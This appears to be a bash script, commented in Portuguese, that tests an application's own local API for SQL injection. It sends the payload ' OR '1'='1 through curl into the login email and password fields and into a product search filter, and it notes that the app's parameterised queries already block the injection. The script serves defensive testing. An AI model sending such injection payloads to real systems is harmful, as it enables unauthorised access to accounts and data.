#!/usr/bin/env bash
# ==============================================================================
# Ataque #4 - SQL Injection em login e filtro de busca (OWASP A05:2025)
# O que tenta fazer:
#   1. Envia payload "' OR '1'='1" no e-mail e senha de login.
#   2. Envia payload "' OR '1'='1" no filtro search de /api/v1/products.
# Observacao: no codigo original o Prisma ORM e queries parametrizadas ($queryRaw)
#             ja impedem a injecao SQL.
# ==============================================================================
BASE_URL="${BASE_URL:-http://localhost:3000/api/v1}"

echo "[1/2] Tentando SQLi no login..."
curl -s -i -X POST "$BASE_URL/auth/login" \
  -H "Content-Type: application/json" \
  -d '{"email":"'\'' OR '\''1'\''='\''1","password":"'\'' OR '\''1'\''='\''1"}' | head -n 15

echo -e "\n[2/2] Tentando SQLi no filtro de busca de produtos..."
curl -s -i "$BASE_URL/products?search=%27%20OR%20%271%27=%271" | head -n 15
